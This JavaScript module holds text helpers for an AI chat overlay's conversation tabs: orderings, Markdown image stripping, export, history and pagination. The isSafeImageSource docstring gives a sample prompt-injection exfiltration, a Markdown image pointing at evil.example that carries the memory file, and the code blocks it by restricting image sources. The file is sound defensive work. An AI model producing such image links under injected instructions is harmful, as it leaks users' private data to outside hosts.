/*
 * @package   AITiny
 * @copyright Copyright (c)2026 Nicholas K. Dionysopoulos / Akeeba Ltd
 * @license   GNU General Public License version 3, or later
 */

/**
 * Pure text helpers of the AI overlay's Ask and Conversations tabs. No imports, no DOM: tested with `node --test`
 * (tests/js/sidecar-text.test.mjs).
 */

/**
 * The orderings of the Conversations list, in display order. The first one is the default.
 *
 * @type {ReadonlyArray<{ordering: string, direction: string}>}
 */
export const ORDERINGS = Object.freeze([
    {ordering: "modified", direction: "desc"},
    {ordering: "modified", direction: "asc"},
    {ordering: "created", direction: "desc"},
    {ordering: "created", direction: "asc"},
    {ordering: "title", direction: "asc"},
    {ordering: "title", direction: "desc"},
]);

/**
 * The most messages sent as the history of a conversation which is not saved (the server's limit).
 *
 * @type {number}
 */
export const MAX_CONTEXT = 100;

/**
 * Parses an ordering select value, `<ordering>:<direction>`. Unknown values give the default ordering.
 *
 * @param   {string} value  E.g. `created:asc`.
 * @returns {{ordering: string, direction: string}}
 */
export function parseOrdering(value)
{
    const [ordering, direction] = String(value ?? "").split(":");
    const found                 = ORDERINGS.find(item => item.ordering === ordering && item.direction === direction);

    return {...(found ?? ORDERINGS[0])};
}

/**
 * Matches a fenced code block's opening or closing line.
 *
 * @type {RegExp}
 */
const FENCE = /^ {0,3}(`{3,}|~{3,})/;

/**
 * Splits Markdown into fenced code blocks and the text between them.
 *
 * @param   {string} markdown
 * @returns {Array<{code: boolean, text: string}>}  Segments which join back to the input.
 */
function splitFences(markdown)
{
    const segments = [];
    const lines    = markdown.split("\n");
    let current    = {code: false, lines: []};
    let fence      = null;

    const flush = () =>
    {
        if (current.lines.length)
        {
            segments.push({code: current.code, text: current.lines.join("\n")});
        }
    };

    for (const line of lines)
    {
        const match = line.match(FENCE);

        if (fence === null && match)
        {
            flush();
            fence   = match[1];
            current = {code: true, lines: [line]};

            continue;
        }

        current.lines.push(line);

        // A closing fence: the same character, at least as long, nothing else on the line.
        if (fence !== null && match && match[1][0] === fence[0] && match[1].length >= fence.length
            && line.trim() === match[1])
        {
            flush();
            fence   = null;
            current = {code: false, lines: []};
        }
    }

    flush();

    // Keep the line breaks between segments.
    return segments.map((segment, index) => ({
        code: segment.code,
        text: index < segments.length - 1 ? segment.text + "\n" : segment.text,
    }));
}

/**
 * A link destination, allowing one level of nested parentheses: `(url)`, `(url "title")`, `(a_(b).png)`.
 *
 * @type {string}
 */
const DESTINATION = String.raw`\((?:[^()\n]|\([^()\n]*\))*\)`;

/**
 * Inline code spans (kept), HTML images, Markdown inline and reference images (removed).
 *
 * @type {RegExp}
 */
const IMAGES = new RegExp(
    String.raw`(\`+)[^\`]*?\1|<img\b[^>]*>|!\[(?:[^\[\]\n]|\[[^\]\n]*\])*\](?:` + DESTINATION + String.raw`|\[[^\]\n]*\])`,
    "gi"
);

/**
 * Links left without text once the image inside them is removed, e.g. `[](https://example.com)`.
 *
 * @type {RegExp}
 */
const EMPTY_LINKS = new RegExp(String.raw`(\`+)[^\`]*?\1|\[\s*\]` + DESTINATION, "g");

/**
 * Removes the images from Markdown: inline `![alt](url)` and reference `![alt][ref]` images, and HTML `<img>` tags.
 * Code (fenced blocks and inline spans) is left alone. Links which only wrapped an image go away with it.
 *
 * @param   {string} markdown
 * @returns {string}
 */
export function stripMarkdownImages(markdown)
{
    if (typeof markdown !== "string" || markdown === "")
    {
        return "";
    }

    const keepCode = (match, ticks) => ticks ? match : "";

    return splitFences(markdown.replace(/\r\n?/g, "\n"))
        .map(segment =>
        {
            if (segment.code)
            {
                return segment.text;
            }

            return segment.text
                .replace(IMAGES, keepCode)
                .replace(EMPTY_LINKS, keepCode)
                // Lines which held nothing but an image.
                .replace(/^[ \t]+$/gm, "")
                .replace(/\n{3,}/g, "\n\n");
        })
        .join("")
        .trim();
}

/**
 * Makes a file name out of a title: lower case letters and digits of any script, separated by dashes.
 *
 * @param   {string} title
 * @param   {string} [fallback]   Used when nothing is left of the title.
 * @param   {number} [maxLength]
 * @returns {string}
 */
export function slugify(title, fallback = "conversation", maxLength = 80)
{
    const slug = String(title ?? "")
        .normalize("NFKD")
        .replace(/\p{M}+/gu, "")
        .toLowerCase()
        .replace(/[^\p{L}\p{N}]+/gu, "-")
        .replace(/^-+|-+$/g, "");

    const short = [...slug].slice(0, maxLength).join("").replace(/-+$/, "");

    return short !== "" ? short : fallback;
}

/**
 * Builds the Markdown export of a conversation: `# Title`, then a `## You` / `## AI` section per message.
 *
 * @param   {Object}   args
 * @param   {string}   args.title
 * @param   {Array<{role: string, content: string, created?: string|null, attachments?: Array<{name: string}>}>}
 *                     args.messages
 * @param   {Object}   args.labels      `user`, `assistant` (section headings), `attachments` (with a `%s` for the
 *                                      list of file names).
 * @param   {Function} [args.formatDate]  ISO-8601 date => display text; empty or missing dates are left out.
 * @returns {string}
 */
export function buildMarkdownExport({title, messages, labels, formatDate = null})
{
    const oneLine = text => String(text ?? "").replace(/\s+/g, " ").trim();
    const lines   = [`# ${oneLine(title)}`, ""];

    for (const message of Array.isArray(messages) ? messages : [])
    {
        if (!message || !["user", "assistant"].includes(message.role))
        {
            continue;
        }

        const label = message.role === "user" ? labels.user : labels.assistant;
        let date    = "";

        if (message.created && typeof formatDate === "function")
        {
            date = oneLine(formatDate(message.created));
        }

        lines.push(`## ${label}${date ? ` · ${date}` : ""}`, "");
        lines.push(String(message.content ?? "").replace(/\r\n?/g, "\n").trim(), "");

        const names = (Array.isArray(message.attachments) ? message.attachments : [])
            .map(attachment => oneLine(attachment?.name))
            .filter(name => name !== "");

        if (names.length && labels.attachments)
        {
            lines.push(`*${labels.attachments.replace("%s", names.join(", "))}*`, "");
        }
    }

    return lines.join("\n").replace(/\n{3,}/g, "\n\n").trimEnd() + "\n";
}

/**
 * Converts the messages of a conversation to the history the server takes (`context`): `[{role, message}]`.
 *
 * Only user and assistant messages with text; at most the newest `max` of them.
 *
 * @param   {Array<{role: string, content: string}>} messages
 * @param   {number} [max]
 * @returns {Array<{role: string, message: string}>}
 */
export function historyContext(messages, max = MAX_CONTEXT)
{
    const context = (Array.isArray(messages) ? messages : [])
        .filter(message => message && ["user", "assistant"].includes(message.role)
                           && typeof message.content === "string" && message.content.trim() !== "")
        .map(message => ({role: message.role, message: message.content}));

    return max > 0 ? context.slice(-max) : [];
}

/**
 * The page numbers to show in a pagination bar: the first and last pages, and the pages around the current one.
 * `null` stands for a gap ("…"). A gap of a single page shows that page instead.
 *
 * @param   {number} current     1-based.
 * @param   {number} totalPages
 * @param   {number} [siblings]  Pages shown on each side of the current one.
 * @returns {Array<number|null>}
 */
export function pageList(current, totalPages, siblings = 1)
{
    totalPages = Math.max(0, Math.floor(totalPages));

    if (totalPages === 0)
    {
        return [];
    }

    current = Math.min(totalPages, Math.max(1, Math.floor(current)));

    const pages = new Set([1, totalPages]);

    for (let page = current - siblings; page <= current + siblings; page++)
    {
        if (page >= 1 && page <= totalPages)
        {
            pages.add(page);
        }
    }

    const sorted = [...pages].sort((a, b) => a - b);
    const result = [];

    sorted.forEach((page, index) =>
    {
        const previous = index > 0 ? sorted[index - 1] : null;

        if (previous !== null && page - previous === 2)
        {
            result.push(previous + 1);
        }
        else if (previous !== null && page - previous > 2)
        {
            result.push(null);
        }

        result.push(page);
    });

    return result;
}

/**
 * The MIME type of a data URI, lower case; empty when it isn't one.
 *
 * @param   {string} dataUri
 * @returns {string}
 */
export function dataUriMime(dataUri)
{
    const match = /^data:([a-z0-9.+-]+\/[a-z0-9.+-]+)[;,]/i.exec(String(dataUri ?? ""));

    if (!match)
    {
        return "";
    }

    const mime = match[1].toLowerCase();

    return mime === "image/jpg" ? "image/jpeg" : mime;
}

/**
 * A file name for an image selected on the page: the last part of its URL's path, else `image-<n>.<ext>`.
 *
 * @param   {string} src    The image's URL (may be a data URI).
 * @param   {number} index  1-based position, for the fallback name.
 * @param   {string} mime   The image's MIME type, for the fallback extension.
 * @returns {string}
 */
export function imageName(src, index, mime = "")
{
    const source = String(src ?? "");

    if (source !== "" && !source.startsWith("data:"))
    {
        const path = source.split(/[?#]/)[0];
        let name   = path.substring(path.lastIndexOf("/") + 1);

        try
        {
            name = decodeURIComponent(name);
        }
        catch (e)
        {
            // Keep it encoded.
        }

        if (/\.[a-z0-9]{2,5}$/i.test(name))
        {
            return name;
        }
    }

    const extension = {
        "image/jpeg":    "jpg",
        "image/png":     "png",
        "image/gif":     "gif",
        "image/webp":    "webp",
        "image/bmp":     "bmp",
        "image/svg+xml": "svg",
    }[String(mime).toLowerCase()] ?? "png";

    return `image-${index}.${extension}`;
}

/**
 * May an image in an AI reply load by itself?
 *
 * Only a `data:image/` URI, or an http(s) URL on the page's own origin (relative or absolute). Anything else could
 * send data to a third party as soon as the reply is shown: a prompt injection can make the AI write
 * `![](https://evil.example/?d=<the memory file>)`.
 *
 * @param   {string}      src     The image's URL, as written.
 * @param   {string}      base    The URL relative URLs resolve against (`document.baseURI`).
 * @param   {string|null} origin  The page's origin (`window.location.origin`); default: the origin of `base`.
 * @returns {boolean}
 */
export function isSafeImageSource(src, base, origin = null)
{
    const value = typeof src === "string" ? src.trim() : "";

    if (value === "")
    {
        return false;
    }

    if (/^data:image\//i.test(value))
    {
        return true;
    }

    try
    {
        const url = new URL(value, base);

        return (url.protocol === "http:" || url.protocol === "https:")
               && url.origin === (origin ?? new URL(base).origin);
    }
    catch (e)
    {
        return false;
    }
}

/**
 * What an image which may not load becomes: a link to it, with its alternative text or its URL as the text.
 *
 * @param   {string} src   The image's URL, as written.
 * @param   {string} alt   The image's alternative text.
 * @param   {string} base  The URL relative URLs resolve against (`document.baseURI`).
 * @returns {{href: (string|null), text: string}}  `href` is null when the URL is not an http(s) one; then only the
 *                                                  text is shown.
 */
export function imageLink(src, alt, base)
{
    const value = typeof src === "string" ? src.trim() : "";
    const label = typeof alt === "string" ? alt.trim() : "";
    let href    = null;

    try
    {
        const url = new URL(value === "" ? "about:blank" : value, base);

        if (url.protocol === "http:" || url.protocol === "https:")
        {
            href = url.href;
        }
    }
    catch (e)
    {
        // Not a URL: text only.
    }

    return {href, text: label || href || value};
}
